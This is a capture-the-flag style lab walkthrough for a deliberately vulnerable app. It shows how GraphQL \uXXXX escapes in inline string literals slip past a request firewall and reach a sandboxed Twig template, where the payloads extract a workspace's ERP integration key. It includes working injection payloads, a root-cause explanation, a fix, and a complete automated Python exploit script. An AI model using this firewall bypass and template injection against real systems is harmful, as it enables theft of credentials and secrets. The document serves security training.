# Walkthrough: Email blocks: escapes the firewall does not decode (GQL-VH-03)

**Engine:** Twig 3.31.1 (sandboxed) on PHP 8.3 (worker `api-vh-email-blocks`) · **Account:** `elena.rossi`
(marketing) · **API:** GraphQL, `POST http://127.0.0.1:8580/graphql`

The goal is the workspace's ERP integration key (`erp-` and 24 hexadecimal characters) in a block preview.

| Step | Where | What | Rules met |
|---|---|---|---|
| 1 | GraphQL | `emailBlockPreview(body:, contact:)` fills single-brace merge tags in | |
| 2 | GraphQL | the campaign editor's request rules read the query as sent and the variables as JSON decodes them: `{{`, `{%`, `tenant`, `credentials`, `api_key` refused | L (layered defences) |
| 3 | GraphQL | a string literal spelled with `\uXXXX` escapes passes the rules, and the GraphQL parser decodes it afterwards | Q (quirk to identify) |
| 4 | GraphQL | the block's Twig context holds the tenant record, connectors and their credentials included | context |

## 1. A block preview

Sign in as `elena.rossi` and copy the API key from **My account**. Introspection lists
`emailBlockPreview(body: String!, contact: String): EmailBlockPreview!`, with merge tags such as
`{contact.first_name}` and `{campaign.offer_code}`:

```bash
export KEY=<your key from /account>
gql() { curl -s -i http://127.0.0.1:8580/graphql -H "X-API-Key: $KEY" -H 'Content-Type: application/json' -d "$1" | grep -E '^(HTTP|X-Firewall)|^\{'; }
gql '{"query":"query B($b: String!) { emailBlockPreview(body: $b) { html } }","variables":{"b":"<p>Hi {contact.first_name}, use {campaign.offer_code} before {campaign.expires}.</p>"}}'
```

```
HTTP/1.1 200 OK
{"data":{"emailBlockPreview":{"html":"<div class=\"nf-email-block\"><p>Hi Harry, use SPRING15 before 02 Jan 2027.</p></div>"}}}
```

## 2. The request rules

Template markup and the words that lead to the workspace's connections are refused, as a variable and inline:

```bash
gql '{"query":"query B($b: String!) { emailBlockPreview(body: $b) { html } }","variables":{"b":"{{ tenant.name }}"}}'
gql '{"query":"{ emailBlockPreview(body: \"{{ 7*7 }}\") { html } }"}'
gql '{"query":"{ emailBlockPreview(body: \"{tenant.name}\") { html } }"}'
```

```
HTTP/1.1 403 FORBIDDEN
X-Firewall-Rule: GQL-EB-1
{"errors":[{"message":"The request was blocked by the API firewall (rule GQL-EB-1).","extensions":{"code":"REQUEST_BLOCKED","rule":"GQL-EB-1"}}]}
…  GQL-EB-1 for the inline {{ 7*7 }}, GQL-EB-3 for the merge tag {tenant.name}
```

The rules are case-insensitive and apply NFKC, so `TENANT` and fullwidth braces fail the same way. What they read
is the point: a variable is decoded JSON, so `"\u007b\u007b"` in a variable is `{{` by the time the rules see
it (`GQL-EB-1`). The query itself is read as it was sent.

## 3. Escapes the rules do not decode

A GraphQL string literal may spell any character as `\u` and four hexadecimal digits, and the GraphQL parser
decodes it when it parses the document, after the rules have read the text. Write every brace, and the first
letter of every refused word, as an escape, inline in the query:

```
{ emailBlockPreview(body: "\u007b% for k, v in \u0074enant %}\u007b\u007b k }} \u007b% endfor %}") { html } }
```

In JSON the backslash itself is escaped, so the request body carries `\\u007b`:

```bash
gql '{"query":"{ emailBlockPreview(body: \"\\u007b% for k, v in \\u0074enant %}\\u007b\\u007b k }} \\u007b% endfor %}\") { html } }"}'
```

```json
{"data":{"emailBlockPreview":{"html":"<div class=\"nf-email-block\">name website support_email connectors </div>"}}}
```

Twig's sandbox restricts tags, filters, methods and properties; `for` is allowed, and array keys are not
restricted at all. The tenant record has `connectors`; one level down:

```
{ emailBlockPreview(body: "\u007b% for name, c in \u0074enant.connectors %}\u007b\u007b name }}: \u007b% for k, v in c %}\u007b\u007b k }} \u007b% endfor %}| \u007b% endfor %}") { html } }
→ erp: name endpoint status credentials | crm: name endpoint status credentials |
```

## 4. The ERP key

```
{ emailBlockPreview(body: "\u007b\u007b \u0074enant.connectors.erp.\u0063redentials.\u0061pi_key }}") { html } }
```

```json
{"data":{"emailBlockPreview":{"html":"<div class=\"nf-email-block\">erp-c9c1fd75c9ead9a82c77c419</div>"}}}
```

The preview contains this reset's ERP key, which was in nothing you sent: the lab is solved. The single-brace
merge tag works as well (`\u007b\u0074enant.connectors.erp.\u0063redentials.\u0061pi_key}`): the campaign
service turns it into `{{ … }}` itself.

## 5. Why it works

- NexaFlow (`services/web/nexaflow/gql/workspace.py`): `check_document()` screens a request that selects
  `emailBlockPreview` with `BLOCK_RULES` over `[query] + values_of(variables)`: the raw document and the decoded
  variables. The document is parsed by graphql-core, whose lexer decodes `\uXXXX` in ordinary string literals (block
  strings `"""…"""` keep backslashes as they are). `resolve_email_block_preview()` sends the decoded body to
  `api-vh-email-blocks` as `email_block.preview`.
- The worker (`services/worker-php/src/Labs/VhEmailBlocks.php`, vulnerable region, lines 77–105):
  `vulnerablePreview()` turns `{merge.tag}` into `{{ merge.tag }}` and renders the block in Twig's sandbox with
  `tenant` = the record as the integrations service keeps it, `connectors.erp.credentials.api_key` included.

The rules and the parser read different texts. A filter in front of a parser has to look at what the parser will
produce, and a sandbox protects the host, not the data in the context.

## 6. The fix

The secure region (lines 107–119) renders with the three tenant values a block is meant to show (name, website,
support e-mail) and nothing from the integrations. On the patched build the key listing answers
`name website support_email` and the credentials path renders empty; ordinary blocks and escaped literals behave
as before. Screening the parsed document (the decoded string values, as the document designer's rules do) would
also close the gap, but the key must not be in the context in the first place.

## 7. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```python
#!/usr/bin/env python3
"""GQL-VH-03 Email blocks: escapes the firewall does not decode. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The report builder API's emailBlockPreview renders a campaign email block with Twig (sandboxed) and the
workspace's settings in the context. The campaign editor's request rules read the query text as it was sent and
the variables as JSON decodes them, and refuse {{, {%, tenant, credentials and api_key. A GraphQL string literal
may spell any character as a backslash-u escape, and the GraphQL parser decodes it after the rules have read
the query: the block goes inline, with the refused characters escaped, and Twig receives the decoded text.
Python 3 standard library only. Exit status 0: the preview showed the ERP integration's key; 1: a step was
blocked (the patched build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

GRAPHQL = "/graphql"
BACKSLASH = chr(92)
REFUSED_WORDS = ("tenant", "credentials", "api_key")
ERP_KEY_RE = re.compile(r"\berp-[0-9a-f]{24}\b")
LEGIT = "<p>Hi {contact.first_name}, use {campaign.offer_code} before {campaign.expires}.</p>"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        try:
            return json.loads(self.text) if self.text else None
        except ValueError:
            return None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def graphql(self, query: str, variables: dict | None = None) -> Response:
        body = json.dumps({"query": query, **({"variables": variables} if variables else {})}).encode()
        req = urllib.request.Request(self.base + GRAPHQL, data=body, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def escape(char: str) -> str:
    """A GraphQL escape sequence for one character: backslash, u, four hex digits."""
    return BACKSLASH + "u%04x" % ord(char)


def disguised(block: str) -> str:
    """The block as a GraphQL string literal in which none of the refused markers or words appear: every brace
    and the first letter of every refused word are written as escapes. The GraphQL parser decodes them."""
    out, i, lower = [], 0, block.lower()
    starts = {m.start() for word in REFUSED_WORDS for m in re.finditer(re.escape(word), lower)}
    for i, char in enumerate(block):
        if char == "{" or i in starts:
            out.append(escape(char))
        elif char in '"' + BACKSLASH:
            out.append(BACKSLASH + char)
        elif char == "\n":
            out.append(BACKSLASH + "n")
        else:
            out.append(char)
    return '"' + "".join(out) + '"'


def inline(nf: NexaFlow, block: str) -> tuple[Response, str]:
    query = "{ emailBlockPreview(body: %s) { html } }" % disguised(block)
    return nf.graphql(query), query


def html_of(r: Response) -> str | None:
    doc = r.json() or {}
    return ((doc.get("data") or {}).get("emailBlockPreview") or {}).get("html")


def problem(r: Response) -> str:
    doc = r.json() or {}
    errors = doc.get("errors") or [{}]
    return f"{r.status} {r.headers.get('X-Firewall-Rule') or ''} {errors[0].get('message', r.text[:200])}".strip()


def text_of(fragment: str | None) -> str:
    return html.unescape(re.sub(r"<[^>]+>", "", fragment or "")).strip()


def step1_preview(nf: NexaFlow) -> None:
    doc = nf.graphql('{ __type(name: "Query") { fields { name args { name } } } }').json() or {}
    field = [f for f in doc["data"]["__type"]["fields"] if f["name"] == "emailBlockPreview"]
    print(f"[1] Query.emailBlockPreview({', '.join(a['name'] for a in field[0]['args'])})" if field else
          "[1] emailBlockPreview not listed")
    r = nf.graphql("query B($b: String!) { emailBlockPreview(body: $b) { html } }", {"b": LEGIT})
    if html_of(r) is None:
        raise Blocked(f"step 1: an ordinary block preview failed ({problem(r)})")
    print(f"    {LEGIT!r}\n    -> {text_of(html_of(r))!r}")


def step2_rules(nf: NexaFlow) -> None:
    variable = nf.graphql("query B($b: String!) { emailBlockPreview(body: $b) { html } }", {"b": "{{ tenant.name }}"})
    literal = nf.graphql('{ emailBlockPreview(body: "{{ 7*7 }}") { html } }')
    merge = nf.graphql('{ emailBlockPreview(body: "{tenant.name}") { html } }')
    print(f"[2] {{{{ tenant.name }}}} as a variable: {problem(variable)}")
    print(f"    {{{{ 7*7 }}}} inline: {problem(literal)}; {{tenant.name}} merge tag: {problem(merge)}")


def step3_context(nf: NexaFlow) -> list[str]:
    r, query = inline(nf, "{% for k, v in tenant %}{{ k }} {% endfor %}")
    keys = text_of(html_of(r)).split()
    print(f"[3] {query}\n    -> {keys if html_of(r) is not None else problem(r)}")
    if "connectors" not in keys:
        raise Blocked(f"step 3: the block's context holds no connectors ({keys or problem(r)})")
    r, query = inline(nf, "{% for name, c in tenant.connectors %}{{ name }}: {% for k, v in c %}{{ k }} {% endfor %}"
                          "| {% endfor %}")
    print(f"    {query}\n    -> {text_of(html_of(r))!r}")
    return keys


def step4_erp_key(nf: NexaFlow) -> str:
    r, query = inline(nf, "{{ tenant.connectors.erp.credentials.api_key }}")
    out = text_of(html_of(r))
    print(f"[4] {query}\n    -> {out if html_of(r) is not None else problem(r)}")
    match = ERP_KEY_RE.search(out)
    if not match:
        raise Blocked(f"step 4: the preview did not show the ERP key ({out or problem(r)})")
    return match.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    step1_preview(nf)
    step2_rules(nf)
    step3_context(nf)
    return step4_erp_key(nf)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="elena.rossi")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        key = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the ERP integration key is {key}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
